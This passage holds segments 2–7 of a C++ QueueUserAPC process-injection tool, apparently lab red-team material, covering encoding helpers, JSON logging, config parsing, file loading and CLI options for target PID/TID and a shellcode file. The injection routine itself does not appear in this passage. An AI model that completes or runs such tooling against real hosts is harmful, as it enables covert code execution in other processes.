本段提供字符串边界的基础工具：`to_utf8`/`to_wide` 在宽字符 API 与 UTF-8 日志/配置之间转换，`valid_utf8` 逐字节校验配置文本并拒绝超长编码、代理码点与越界码点，`hex` 格式化日志中的地址与掩码。输入为待转换或待校验的字符串，输出为转换结果或布尔结论；非法编码统一返回 `false`，由调用方按场景映射为 `E_ARG`(1) 或 `E_VERIFY`/`E_JSON`(3)。

```cpp
// QueueUserAPC注入.cpp 第 2/10 段：UTF-16/UTF-8 转换、UTF-8 校验与十六进制格式化

// to_utf8：把 UTF-16 宽字符串转为 UTF-8，用于命令行参数、环境变量与进程映像路径。
// 输入 w 为待转宽字符串；输出 out 为 UTF-8 结果；成功返回 true，转换失败（含孤立代理项）返回 false，
// 调用方按场景映射为 E_ARG(1) 或 E_INTERNAL(2)。使用 WC_ERR_INVALID_CHARS 拒绝非法 UTF-16。
bool to_utf8(const std::wstring& w, std::string& out) {
    // 空输入直接返回空串，避免两次 API 调用
    if (w.empty()) { out.clear(); return true; }
    // 第一次调用只取所需字节数；返回 <=0 表示含非法 UTF-16 序列
    int n = WideCharToMultiByte(CP_UTF8, WC_ERR_INVALID_CHARS, w.c_str(), (int)w.size(), nullptr, 0, nullptr, nullptr);
    if (n <= 0) return false;
    // 按所需长度预分配后二次转换；返回字节数与预期不符视为失败
    out.resize((size_t)n);
    return WideCharToMultiByte(CP_UTF8, WC_ERR_INVALID_CHARS, w.c_str(), (int)w.size(), &out[0], n, nullptr, nullptr) == n;
}
// to_wide：把 UTF-8 字符串转为 UTF-16，供 CreateFileW 等宽字符 API 使用。
// 输入 s 为 UTF-8 文本；输出 out 为宽字符串；成功返回 true，非法 UTF-8（MB_ERR_INVALID_CHARS）返回 false，
// 由 read_file 归为 E_ARG(1)。
bool to_wide(const std::string& s, std::wstring& out) {
    // 空输入直接返回空串
    if (s.empty()) { out.clear(); return true; }
    // 第一次调用取所需宽字符数；<=0 表示输入不是合法 UTF-8
    int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), (int)s.size(), nullptr, 0);
    if (n <= 0) return false;
    // 预分配后二次转换，长度不一致即视为失败
    out.resize((size_t)n);
    return MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), (int)s.size(), &out[0], n) == n;
}
// valid_utf8：逐字节校验配置文本是否为合法 UTF-8；BOM 由 load_json 单独拒绝，本函数只校验编码。
// 输入 s 为原始字节；合法返回 true，出现截断序列、非法续字节、超长编码、代理码点或 >U+10FFFF 返回 false。
bool valid_utf8(const std::string& s) {
    size_t i = 0;
    while (i < s.size()) {
        unsigned char c = (unsigned char)s[i];
        // ASCII 单字节直接通过
        if (c < 0x80) { ++i; continue; }
        // 按首字节高位模式判定长度：110xxxxx=2、1110xxxx=3、11110xxx=4，其余（含 0x80-0xBF 续字节与 0xF8+）非法
        size_t len = (c & 0xE0) == 0xC0 ? 2 : (c & 0xF0) == 0xE0 ? 3 : (c & 0xF8) == 0xF0 ? 4 : 0;
        if (!len || i + len > s.size()) return false;   // 长度非法或序列被截断
        // 取首字节有效位作为码点初值，再逐字节左移 6 位拼接续字节低 6 位
        uint32_t cp = c & (len == 2 ? 0x1F : len == 3 ? 0x0F : 0x07);
        for (size_t k = 1; k < len; ++k) {
            unsigned char d = (unsigned char)s[i + k];
            if ((d & 0xC0) != 0x80) return false;       // 续字节必须为 10xxxxxx
            cp = (cp << 6) | (d & 0x3F);
        }
        // 拒绝超长编码（2 字节 <0x80、3 字节 <0x800、4 字节 <0x10000）、超出 Unicode 上限与 UTF-16 代理区码点
        if ((len == 2 && cp < 0x80) || (len == 3 && cp < 0x800) || (len == 4 && cp < 0x10000) ||
            cp > 0x10FFFF || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += len;                                        // 跳过本码点全部字节
    }
    return true;
}
// hex：把 64 位无符号整数格式化为 "0x" + 大写十六进制，用于日志地址、掩码与错误详情；
// 24 字节缓冲足以容纳 "0x" 加 16 位数字与结尾 NUL；不抛异常，始终返回可读字符串。
std::string hex(uint64_t v) { char b[24]; std::snprintf(b, sizeof b, "0x%llX", (unsigned long long)v); return b; }
```
条件：见卡头前提；本段在命令行、环境变量、配置与路径转换时执行，输入须为合法 UTF-16/UTF-8，非法序列由转换函数返回 `false` 交上层报错。
检测/噪声：无独立行为，随主流程（配置合并与参数校验、注入主流程）触发。

### 3. 错误码映射、日志级别、JSON Lines 输出与运行选项

本段实现日志与选项基础设施：`winerr` 把本卡会区分的 Win32 错误码转成名称加数值，`level_of`/`u32` 做级别与十进制 `uint32` 解析，`emit_log` 按 D02 字段组装单行 JSON 写到 `stderr`，`Opt` 保存四层合并的运行选项，`fatal` 统一记录致命错误，`read_env` 读取 `CSKF_*` 环境变量。输入为错误码、级别名、数字文本与环境变量名；输出为日志行、解析结果或退出码；`u32` 对非法文本返回 `false`，由调用方区分 `E_ARG` 与 `E_VERIFY`。

```cpp
// QueueUserAPC注入.cpp 第 3/10 段：错误码映射、日志级别、JSON Lines 输出与运行选项

// winerr：把常见 Win32 错误码转成「名称(十进制)」形式，便于日志同时保留符号名与数值。
// 输入 e 为 GetLastError 返回值；命中表项返回对应名称串，未列出的返回 "Win32=<数值>"。
// 本程序只用 Win32 API，不处理 NTSTATUS（其取值空间与 Win32 错误码不同）。
std::string winerr(unsigned long e) {
    // 仅列出本卡判读分支会区分的 6 个错误码；其余统一走末尾兜底格式
    static const struct { unsigned long c; const char* n; } tab[] = {
        {ERROR_FILE_NOT_FOUND, "ERROR_FILE_NOT_FOUND(2)"}, {ERROR_PATH_NOT_FOUND, "ERROR_PATH_NOT_FOUND(3)"},
        {ERROR_ACCESS_DENIED, "ERROR_ACCESS_DENIED(5)"},   {ERROR_INVALID_HANDLE, "ERROR_INVALID_HANDLE(6)"},
        {ERROR_GEN_FAILURE, "ERROR_GEN_FAILURE(31)"},      {ERROR_INVALID_PARAMETER, "ERROR_INVALID_PARAMETER(87)"}
    };
    for (const auto& t : tab) if (t.c == e) return t.n;
    // 未列入的错误码保留原始数值，避免误判含义
    char b[32]; std::snprintf(b, sizeof b, "Win32=%lu", e); return b;
}
// level_of：把日志级别枚举名映射为 0–3 的过滤权重（DEBUG=0 INFO=1 WARN=2 ERROR=3）。
// 输入 s 为级别字符串；合法返回权重，非法返回 -1，由 validate 归为 E_ARG(1)。
int level_of(const std::string& s) {
    if (s == "DEBUG") return 0; if (s == "INFO") return 1;
    if (s == "WARN") return 2;  if (s == "ERROR") return 3; return -1;
}
// u32：严格解析十进制 uint32，用于 PID、TID 与 --wait-ms；拒绝空串、符号、空白、非数字与溢出。
// 输入 s 为待解析文本；成功写入 out 并返回 true，任何不合法字符或 >0xFFFFFFFF 返回 false。
// 调用方决定错误归类：命令行层归 E_ARG(1)，环境变量/JSON 层归 E_VERIFY(3)。
bool u32(const std::string& s, uint32_t& out) { // 严格十进制 uint32：拒绝符号、空白与溢出
    if (s.empty()) return false;
    uint64_t v = 0;
    // 逐位累加并即时检查上限，防止 64 位中间值溢出前已越界
    for (char c : s) { if (c < '0' || c > '9') return false; v = v * 10 + (uint64_t)(c - '0'); if (v > 0xFFFFFFFFULL) return false; }
    out = (uint32_t)v; return true;
}
// emit_log：按 D02 第 4 节输出一行 JSON Lines 到 stderr。
// 输入 lvl 为级别名、ev 为事件名、rc 为本条结果码、msg 为说明；可选 err 非空时写 err 字段，
// bytes>=0 时写 bytes 字段（不适用时省略，不写 null）。低于 g_min_level 的日志直接丢弃，无返回值。
// 失败时无法上报（stderr 写失败不改变主流程），始终尝试写完整一行并刷新。
void emit_log(const char* lvl, const char* ev, int rc, const std::string& msg,
              const std::string& err = "", long long bytes = -1) {
    // 级别过滤：非法级别名返回 -1，会被任何 g_min_level 拦截
    if (level_of(lvl) < g_min_level) return;
    // 时间戳取系统 UTC 时间，直接格式化为 RFC 3339 毫秒带 Z，不做本地时区换算
    SYSTEMTIME st{}; GetSystemTime(&st); // UTC 毫秒，无本地时区转换
    char ts[40];
    std::snprintf(ts, sizeof ts, "%04u-%02u-%02uT%02u:%02u:%02u.%03uZ",
                  st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond, st.wMilliseconds);
    // msg 截断到 256 字符，并把 CR/LF 替换为空格，保证单行 JSON 不被换行破坏
    std::string m = msg.substr(0, 256);
    for (char& c : m) if (c == '\r' || c == '\n') c = ' ';
    // 非平凡 lambda：对 JSON 字符串做最小转义——双引号与反斜杠加反斜杠，<0x20 控制字符转 \u00xx；
    // 其余字节原样保留（调用方传入的文本已为 UTF-8），返回值可直接嵌入引号内。
    auto esc = [](const std::string& s) { std::string o; for (unsigned char c : s) {
        if (c == '"' || c == '\\') { o.push_back('\\'); o.push_back((char)c); }
        else if (c < 0x20) { char b[8]; std::snprintf(b, sizeof b, "\\u%04x", c); o += b; }
        else o.push_back((char)c); } return o; };
    // 固定 8 字段：ts、level、component、event、session_id、task_id、rc、msg；
    // 本卡无 C2 会话与任务上下文，session_id 与 task_id 固定为空串。
    std::string line = std::string("{\"ts\":\"") + ts + "\",\"level\":\"" + lvl +
        "\",\"component\":\"" + kComp + "\",\"event\":\"" + ev +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + esc(m) + "\"";
    // 可选字段：err 非空才输出；bytes 仅在 >=0 时输出，避免出现 null 字段
    if (!err.empty()) line += ",\"err\":\"" + esc(err) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    line += "}\n";                                      // 每行一个完整对象，行尾严格 \n
    // 直接写 stderr 并立即刷新，确保进程退出前日志不丢
    std::fwrite(line.data(), 1, line.size(), stderr);
    std::fflush(stderr);
}

// Opt：运行期选项集合；字段初值来自第 1 段的编译期默认宏，随后按 CLI > 环境变量 > JSON 覆盖。
// 数字字段先以字符串保存，便于区分来源并按层给出不同错误码（E_ARG 与 E_VERIFY）。
struct Opt {
    std::string cfg = CSKF_CONFIG_DEFAULT, pid = CSKF_TARGET_PID_DEFAULT, tid = CSKF_TID_DEFAULT;
    std::string sh = CSKF_SHELLCODE_FILE_DEFAULT, lvl = CSKF_LOG_LEVEL_DEFAULT, mode = "rw-then-rx"; // 默认先 RW 后 RX，rwx 仅作对照
    uint32_t wait_ms = 0; bool probe = false, selftest = false;  // 等待毫秒数、可告警探测开关、离线自检开关
};
// fatal：记录一条 ERROR/fatal 日志（err 为「短码: 说明」）并返回退出码 rc，供调用方直接 return。
// 输入 rc 为 0–4 的退出码、code 为 E_* 短码、msg 为说明；无副作用以外的状态修改。
int fatal(int rc, const char* code, const std::string& msg) {
    emit_log("ERROR", "fatal", rc, msg, std::string(code) + ": " + msg); return rc;
}
// read_env：读取环境变量并转为 UTF-8；未设置、空值、超长（>=4096 宽字符）或转换失败均返回 false。
// 输入 name 为窄字符变量名；输出 out 为 UTF-8 值；调用方仅在返回 true 时视为该层提供了值。
bool read_env(const char* name, std::string& out) { // 宽字符读环境并转 UTF-8，空值视为未设置
    // 4096 宽字符缓冲覆盖常规环境变量长度；n 为实际字符数（不含 NUL）
    std::wstring w(4096, L'\0');
    DWORD n = GetEnvironmentVariableW(std::wstring(name).c_str(), &w[0], (DWORD)w.size());
    // n==0 表示不存在或空值；n>=缓冲大小表示被截断，一律按未设置处理
    if (n == 0 || n >= w.size()) return false;
    // 截断到实际长度后转 UTF-8，并拒绝转换后为空的变量
    w.resize(n); return to_utf8(w, out) && !out.empty();
}
```
条件：见卡头前提；`read_env` 读取 `CSKF_CONFIG` 等环境变量（宽字符缓冲 4096），`emit_log` 按 `g_min_level` 过滤后写 `stderr`。
检测/噪声：程序自产 JSON Lines 日志写到 `stderr`（参数/配置错误时经 `fatal` 输出 `fatal` 事件），不是系统遥测；不含载荷字节与凭据。

### 4. 最小严格 JSON 对象解析器

本段在已通过 UTF-8 校验的配置文本上做单遍严格解析：`JVal` 保存字段类别与原始文本，`JObj::parse` 要求顶层为对象、键唯一、无尾随逗号与多余内容，`str`/`val` 处理字符串转义、`\uXXXX` 代理对与数字语法。输入为配置文本与错误串引用，输出为字段表或错误原因；任何语法或约束违例返回 `false` 并由 `load_json` 归为 `E_JSON`(3)，解析器自身不抛异常。

```cpp
// QueueUserAPC注入.cpp 第 4/10 段：最小严格 JSON 对象解析器
// JVal 保存单个字段的类别与原始文本；JObj 在已通过 UTF-8 校验的文本上做单遍解析，
// 拒绝顶层非对象、重复键、非法字符串/数字、尾随逗号与多余内容；解析失败只写错误串，不抛异常。
struct JVal {
    enum K { Str, Num, Other } k = Other;       // 字段类别：字符串、数字、其他（布尔/null/数组/对象）
    std::string t;                              // Str/Num 的原始文本；Other 不使用
};
class JObj {
public:
    // 构造：持有输入文本与错误输出字符串的引用，解析游标 p_ 从 0 开始，seen_ 记录已出现的键
    JObj(const std::string& s, std::string& e) : s_(s), e_(e) {}
    // 解析顶层 JSON 对象到 out：成功返回 true；任何语法/约束错误经 fail 写入 e_ 并返回 false。
    // 约束：首字符必须为 '{'，允许空对象；键不得重复；值解析后只接受 ',' 或 '}'；对象结束后不得有多余字符。
    bool parse(std::map<std::string, JVal>& out) {
        // 跳过前导空白后要求顶层为对象，否则直接报错（D02：顶层须为对象，退出 3）
        ws(); if (!take('{')) return fail("top level is not object");
        // 空对象 "{}" 合法，直接返回成功
        if (take('}')) return true;
        for (;;) {
            // 读取键名；重复键按 D02 视为配置错误，避免后值覆盖前值产生歧义
            std::string k; if (!str(k)) return fail("invalid key");
            if (!seen_.insert(k).second) return fail("duplicate key");
            // 键后必须是 ':'，再解析值并存入 out；值类型由 JVal::k 标记供上层校验
            ws(); if (!take(':')) return fail("expected ':'");
            ws(); JVal v; if (!val(v)) return false; out[k] = v;
            // 值后只允许 '}' 结束或 ',' 继续下一对；尾随逗号会因下一轮键解析失败而被拒绝
            ws(); if (take('}')) break;
            if (!take(',')) return fail("expected ',' or '}'");
        }
        // 对象结束后仅允许空白，出现其他内容即判为多余内容
        ws(); return p_ == s_.size() ? true : fail("trailing content");
    }
private:
    // 成员：输入文本与错误串引用、当前扫描位置、已见键集合（用于重复键检测）
    const std::string& s_; std::string& e_; size_t p_ = 0; std::map<std::string, int> seen_;
    // 记录错误原因并返回 false，供 parse 及各解析子函数统一失败出口
    bool fail(const char* m) { e_ = m; return false; }
    // 跳过 JSON 允许的四种空白字符（空格、制表、CR、LF），不处理其他空白
    void ws() { while (p_ < s_.size() && (s_[p_] == ' ' || s_[p_] == '\t' || s_[p_] == '\r' || s_[p_] == '\n')) ++p_; }
    // 若当前字符等于 c 则前进一格并返回 true，否则不动并返回 false
    bool take(char c) { if (p_ < s_.size() && s_[p_] == c) { ++p_; return true; } return false; }
    // 把已解码的 Unicode 码点按 UTF-8 规则写入 o：1 字节 (<0x80)、2 字节 (<0x800)、
    // 3 字节 (<0x10000，代理对已在上层合并)、4 字节（补充平面）；调用方保证码点合法
    static void u8(uint32_t c, std::string& o) {
        if (c < 0x80) o.push_back((char)c);
        else if (c < 0x800) { o.push_back((char)(0xC0 | (c >> 6))); o.push_back((char)(0x80 | (c & 0x3F))); }
        else if (c < 0x10000) { o.push_back((char)(0xE0 | (c >> 12))); o.push_back((char)(0x80 | ((c >> 6) & 0x3F))); o.push_back((char)(0x80 | (c & 0x3F))); }
        else { o.push_back((char)(0xF0 | (c >> 18))); o.push_back((char)(0x80 | ((c >> 12) & 0x3F))); o.push_back((char)(0x80 | ((c >> 6) & 0x3F))); o.push_back((char)(0x80 | (c & 0x3F))); }
    }
    // 读取 \u 后的 4 位十六进制并写入 c；输入不足 4 位或出现非十六进制字符时返回 false
    bool hex4(uint32_t& c) {
        if (p_ + 4 > s_.size()) return false; c = 0;
        for (int i = 0; i < 4; ++i) {
            char ch = s_[p_++];
            int d = ch >= '0' && ch <= '9' ? ch - '0' : ch >= 'a' && ch <= 'f' ? ch - 'a' + 10 : ch >= 'A' && ch <= 'F' ? ch - 'A' + 10 : -1;
            if (d < 0) return false; c = (c << 4) | (uint32_t)d;
        }
        return true;
    }
    // 解析一个 JSON 字符串到 o：必须由双引号起止；未转义控制字符 (<0x20) 非法；
    // 支持 \" \\ \/ \b \f \n \r \t 与 \uXXXX；高代理必须紧跟低代理并合并为补充平面码点，
    // 孤立高/低代理、非法转义、未闭合字符串一律返回 false。
    bool str(std::string& o) {
        if (!take('"')) return false; o.clear();
        while (p_ < s_.size()) {
            unsigned char c = (unsigned char)s_[p_++];
            if (c == '"') return true;                 // 遇到闭合引号，字符串完成
            if (c < 0x20) return false; // 未转义控制字符非法
            if (c != '\\') { o.push_back((char)c); continue; } // 普通字符原样保留
            if (p_ >= s_.size()) return false;         // 反斜杠后无转义字符，视为截断
            char e = s_[p_++];
            switch (e) {
                case '"': case '\\': case '/': o.push_back(e); break;
                case 'b': o.push_back('\b'); break; case 'f': o.push_back('\f'); break;
                case 'n': o.push_back('\n'); break; case 'r': o.push_back('\r'); break;
                case 't': o.push_back('\t'); break;
                case 'u': { uint32_t cp = 0; if (!hex4(cp)) return false;
                    if (cp >= 0xD800 && cp <= 0xDBFF) { // 高代理须紧跟低代理
                        if (p_ + 2 > s_.size() || s_[p_] != '\\' || s_[p_ + 1] != 'u') return false;
                        p_ += 2; uint32_t lo = 0;
                        if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;
                        cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00); // 合并代理对为补充平面码点
                    } else if (cp >= 0xDC00 && cp <= 0xDFFF) return false; // 孤立低代理非法
                    u8(cp, o); break; }
                default: return false;                  // 未定义的转义序列非法
            }
        }
        return false;                                   // 到达文本末尾仍未闭合字符串
    }
    // 解析任意 JSON 值：字符串交给 str；对象/数组按括号深度跳过并保留为 Other；
    // true/false/null 记为 Other；数字按 RFC 8259 语法校验并保留原文（上层再做 uint32 解析）。
    bool val(JVal& v) {
        if (p_ >= s_.size()) return false;
        char c = s_[p_];
        if (c == '"') { v.k = JVal::Str; return str(v.t) ? true : fail("invalid string"); }
        if (c == '{' || c == '[') { // 未知嵌套结构按括号深度跳过，同时跳过其中的字符串
            v.k = JVal::Other; char cl = c == '{' ? '}' : ']'; int d = 1; ++p_;
            while (p_ < s_.size() && d > 0) {
                char ch = s_[p_++];
                if (ch == '"') { std::string tmp; if (!str(tmp)) return false; } // 字符串内的括号不计深度
                else if (ch == c) ++d; else if (ch == cl) --d;
            }
            return d == 0;                              // 深度归零才算完整闭合
        }
        if (s_.compare(p_, 4, "true") == 0)  { p_ += 4; v.k = JVal::Other; return true; }
        if (s_.compare(p_, 5, "false") == 0) { p_ += 5; v.k = JVal::Other; return true; }
        if (s_.compare(p_, 4, "null") == 0)  { p_ += 4; v.k = JVal::Other; return true; }
        // 数字：[-] int [. frac] [e|E [+|-] exp]；禁止前导零与尾随点
        size_t st = p_; if (s_[p_] == '-') ++p_;       // 记录起点，可选负号
        if (p_ >= s_.size()) return false;
        if (s_[p_] == '0') ++p_;                        // 整数部分：单个 0 或 1-9 开头的数字串
        else if (s_[p_] >= '1' && s_[p_] <= '9') while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_;
        else return false;
        if (p_ < s_.size() && s_[p_] == '.') { ++p_; if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false;
            while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_; } // 小数点后至少一位数字
        if (p_ < s_.size() && (s_[p_] == 'e' || s_[p_] == 'E')) { ++p_;
            if (p_ < s_.size() && (s_[p_] == '+' || s_[p_] == '-')) ++p_;    // 指数符号可选
            if (p_ >= s_.size() || s_[p_] < '0' || s_[p_] > '9') return false;
            while (p_ < s_.size() && s_[p_] >= '0' && s_[p_] <= '9') ++p_; } // 指数部分至少一位数字
        v.k = JVal::Num; v.t = s_.substr(st, p_ - st); return true;
    }
};
```
条件：见卡头前提；仅解析已读入内存且通过 UTF-8 校验的配置文本，要求顶层为对象、键唯一、无尾随内容，文本 ≤1 MiB。
检测/噪声：无独立行为，随主流程（文件读取与 JSON 配置装载）触发；解析失败只经 `err` 字符串返回，由上层记 `config.load` 错误日志。

### 5. 受限文件读取与 JSON 配置装载

本段实现两个只读装载函数：`read_file` 先校验路径长度与 UTF-8、以 `GENERIC_READ` 打开文件、按上限检查大小并循环读满，`load_json` 在其上增加默认配置可缺失、BOM 拒绝、UTF-8 校验与严格 JSON 解析。输入为路径、字节上限与是否显式配置，输出为文件内容或字段表及错误描述；返回值为退出码（0/1/2/3/4），配置走 `E_JSON`、桩文件走 `E_NOT_FOUND`/`E_VERIFY`/`E_PERM`/`E_INTERNAL`。

```cpp
// QueueUserAPC注入.cpp 第 5/10 段：受限文件读取与 JSON 配置装载

// read_file：以只读方式读取配置或桩文件，先校验路径与大小上限，再循环读满。
// 输入 path 为 UTF-8 路径、max_bytes 为字节上限、allow_missing 仅对默认配置允许缺失、
// cfg 用于区分错误文案与短码（配置走 E_JSON，桩走 E_VERIFY）；输出 out 为文件内容、err 为错误描述。
// 返回值：0 成功（含默认配置缺失）；1 路径非法/显式文件缺失；2 I/O 错误或截断；3 大小非法/超限；4 读取被拒。
int read_file(const std::string& path, size_t max_bytes, bool allow_missing,
              bool cfg, std::string& out, std::string& err) {
    std::wstring w;
    // 路径不得为空、不得超过 260 字符，且必须是合法 UTF-8 才能转宽字符供 CreateFileW 使用
    if (path.empty() || path.size() > kMaxPath || !to_wide(path, w)) { err = "E_ARG: invalid path"; return 1; }
    // 只请求 GENERIC_READ；共享读与删除，不独占文件，不写回任何内容；句柄交给 HandleCloser 关闭
    HandleCloser h(CreateFileW(w.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_DELETE,
                               nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr));
    if (!h) {
        unsigned long e = GetLastError();
        // 文件/路径不存在：默认配置可静默跳过（out 置空返回 0），显式指定或桩文件则报 E_NOT_FOUND(1)
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) {
            if (allow_missing) { out.clear(); return 0; }
            err = "E_NOT_FOUND: file missing (" + winerr(e) + ")"; return 1;
        }
        // 访问被拒（DACL/只读介质等）归 E_PERM(4)，其余打开失败归 E_INTERNAL(2)
        if (e == ERROR_ACCESS_DENIED) { err = "E_PERM: read denied (" + winerr(e) + ")"; return 4; }
        err = "E_INTERNAL: CreateFileW failed (" + winerr(e) + ")"; return 2;
    }
    // 大小校验：空文件（<=0）与超过 max_bytes 的文件一律拒绝；配置报 E_JSON，桩报 E_VERIFY，均退出 3
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h.get(), &sz) || sz.QuadPart <= 0 || (uint64_t)sz.QuadPart > max_bytes) {
        err = cfg ? "E_JSON: config size invalid or exceeds 1 MiB" : "E_VERIFY: payload must be 1 B..16 MiB";
        return 3;
    }
    out.resize((size_t)sz.QuadPart);                    // 按声明大小一次性分配输出缓冲
    size_t got = 0;
    // 循环读取直到读满声明长度；每次最多 64 KiB，避免单次大请求
    while (got < out.size()) {
        DWORD n = 0;
        // ReadFile 失败或返回 0 字节（并发截断）都视为 I/O 错误：清空已读内容并返回 2
        if (!ReadFile(h.get(), &out[got], (DWORD)std::min<size_t>(65536, out.size() - got), &n, nullptr) || n == 0) {
            out.clear(); err = "E_INTERNAL: read I/O error or truncated"; return 2;
        }
        got += n;                                       // 推进写偏移
    }
    return 0;
}

// load_json：装载 JSON 配置文本并解析为字段表。
// 输入 path 为配置路径、explicit_cfg 表示由命令行或环境变量显式指定（缺失即报错）、
// 输出 found 表示是否实际读到配置、fields 为解析结果、err 为错误描述。
// 返回值：0 成功（含默认配置缺失时 found=false）；非 0 为 read_file 或 E_JSON(3) 错误码。
int load_json(const std::string& path, bool explicit_cfg, bool& found,
              std::map<std::string, JVal>& fields, std::string& err) {
    found = false;
    std::string text;
    // 默认配置（未显式指定）允许缺失；cfg=true 使大小/编码错误统一归 E_JSON
    int rc = read_file(path, kMaxCfg, !explicit_cfg, true, text, err);
    if (rc != 0 || text.empty()) return rc; // 默认配置不存在时跳过文件层
    found = true;
    // 显式拒绝 UTF-8 BOM（EF BB BF），D02 要求配置文件为 UTF-8 无 BOM
    if (text.size() >= 3 && (unsigned char)text[0] == 0xEF && (unsigned char)text[1] == 0xBB && (unsigned char)text[2] == 0xBF) {
        err = "E_JSON: UTF-8 BOM is not allowed"; return 3;
    }
    // 先整体校验 UTF-8，避免解析器在非法字节上误判
    if (!valid_utf8(text)) { err = "E_JSON: config is not valid UTF-8"; return 3; }
    // 严格对象解析；失败原因带 E_JSON 前缀返回，调用方统一记 config.load 错误
    std::string perr;
    if (!JObj(text, perr).parse(fields)) { err = "E_JSON: " + perr; return 3; }
    return 0;
}
```
条件：见卡头前提；`read_file` 仅以只读方式打开桩文件或配置文件（`GENERIC_READ`，共享读/删除），路径 ≤260 字符、配置 ≤1 MiB、桩 1 B–16 MiB；显式 `--config`/`CSKF_CONFIG` 缺失退出 1，默认配置缺失跳过。
检测/噪声：只读打开 `<SHELLCODE_FILE>` 或配置一次，产生本机文件读取留痕；不写文件、不建立网络连接；错误经 `payload.load`/`config.load` 日志输出。

### 6. 命令行解析

本段把 `wmain` 的宽字符参数逐个转为 UTF-8 并写入 `Opt`：识别 `--help`、`--probe-alertable`、`--selftest` 三个无值选项与 `--config`/`--pid`/`--tid`/`--shellcode`/`--log-level`/`--mode`/`--wait-ms` 七个带值选项，其中 `--wait-ms` 即时校验为十进制 0..600000。输入为 `argc`/`argv` 与 `Opt`，输出为更新后的选项与返回值；`--help` 返回哨兵 100（由 `wmain` 转为退出 0），未知参数、缺值或非法值经 `fatal` 退出 1（`E_ARG`）。

```cpp
// QueueUserAPC注入.cpp 第 6/10 段：命令行解析

// parse_cli：顺序扫描 wmain 传入的宽字符参数并写入 Opt，只做语法与取值解析，不做跨层校验。
// 输入 argc/argv 为进程参数，输出 o 为被修改的选项；返回 0 表示继续，100 为 --help 哨兵（由 wmain 转成 0），
// 其余返回值即 fatal 产生的退出码 1（E_ARG：参数非法、缺值、未知参数或 --wait-ms 越界）。
int parse_cli(int argc, wchar_t** argv, Opt& o) {
    for (int i = 1; i < argc; ++i) {
        std::string a;
        // 每个参数先转 UTF-8；转换失败（非法 UTF-16）直接按 E_ARG 退出 1
        if (!to_utf8(argv[i], a)) return fatal(1, "E_ARG", "CLI argument is not valid UTF-16");
        // --help 打印用法到 stdout 并返回哨兵 100；不写 JSON 日志，由 wmain 按退出码 0 结束
        if (a == "--help") {
            std::printf("QueueUserAPC injection card (R-C2X-17), x64 only, authorized lab use only.\n"
                        "Usage: QueueUserAPC.exe [--config PATH] [--pid PID] [--tid TID] [--shellcode PATH]\n"
                        "       [--log-level LEVEL] [--mode rwx|rw-then-rx] [--wait-ms MS]\n"
                        "       [--probe-alertable] [--selftest] [--help]\n");
            return 100; // 由 wmain 转成退出码 0
        }
        // 两个无值开关：只置位，不消费后续参数
        if (a == "--probe-alertable") { o.probe = true; continue; }
        if (a == "--selftest") { o.selftest = true; continue; }
        // 带值参数先定位目标字段，再统一读取下一个参数；未匹配的选项视为未知参数
        std::string* dst = nullptr;
        if (a == "--config") dst = &o.cfg;
        else if (a == "--pid") dst = &o.pid;
        else if (a == "--tid") dst = &o.tid;
        else if (a == "--shellcode") dst = &o.sh;
        else if (a == "--log-level") dst = &o.lvl;
        else if (a == "--mode") dst = &o.mode;
        else if (a == "--wait-ms") {
            // --wait-ms 单独解析：必须提供值、可转 UTF-8、为十进制 uint32 且不超过 600000（约 10 分钟）
            std::string v;
            if (i + 1 >= argc || !to_utf8(argv[++i], v)) return fatal(1, "E_ARG", "--wait-ms missing or invalid");
            uint32_t ms = 0;
            if (!u32(v, ms) || ms > 600000) return fatal(1, "E_ARG", "--wait-ms must be decimal 0..600000");
            o.wait_ms = ms; continue;
        } else return fatal(1, "E_ARG", "unknown argument: " + a);
        // 其余带值参数：缺少下一个参数或转换失败都报 E_ARG 退出 1；值原样保存，类型校验留到 validate
        if (i + 1 >= argc || !to_utf8(argv[++i], *dst)) return fatal(1, "E_ARG", "missing value for " + a);
    }
    return 0;
}
```
条件：见卡头前提；命令行经 `wmain` 宽字符接收后转 UTF-8；`--wait-ms` 仅接受十进制 0..600000；未知参数或缺值直接 `fatal` 退出 1（`E_ARG`）。
检测/噪声：无独立行为，随主流程（四层配置合并）触发；`--help` 仅向 `stdout` 打印用法并退出 0。

### 7. 四层配置合并与参数校验

本段按 D02 优先级完成 `命令行 > CSKF_* 环境变量 > JSON 文件 > 编译期默认宏` 的合并，并对 JSON 字段做类型校验、对未知字段只计数；随后 `validate` 在本地检查 PID/TID 排除项、路径长度与 UTF-8、日志级别与 `--mode` 枚举。输入为命令行、环境变量与 JSON 字段表，输出为合并后的 `Opt` 与未知字段计数；JSON 解析/类型错误归 3（`E_JSON`/`E_VERIFY`），环境变量数字错误归 3（`E_VERIFY`），命令行与语义校验失败归 1（`E_ARG`）。

```cpp
// QueueUserAPC注入.cpp 第 7/10 段：四层配置合并与参数校验

// merge_config：按 D02 四层优先级合并配置：命令行 > CSKF_* 环境变量 > JSON 文件 > 编译期默认宏。
// 输入 argc/argv 为进程参数，输出 o 为合并结果、unknown 为 JSON 未知字段计数；
// 返回值 0 表示继续，100 为 --help 哨兵，1/2/3/4 为对应失败退出码（E_ARG、E_JSON、E_VERIFY 等）。
// CLI 数字格式错误归 E_ARG(1)，环境变量数字错误归 E_VERIFY(3)，JSON 字段类型不符归 E_VERIFY(3)。
int merge_config(int argc, wchar_t** argv, Opt& o, int& unknown) {
    unknown = 0;
    // 第一层：命令行；--help 的哨兵 100 或其他错误码原样返回
    int pr = parse_cli(argc, argv, o); if (pr != 0) return pr;
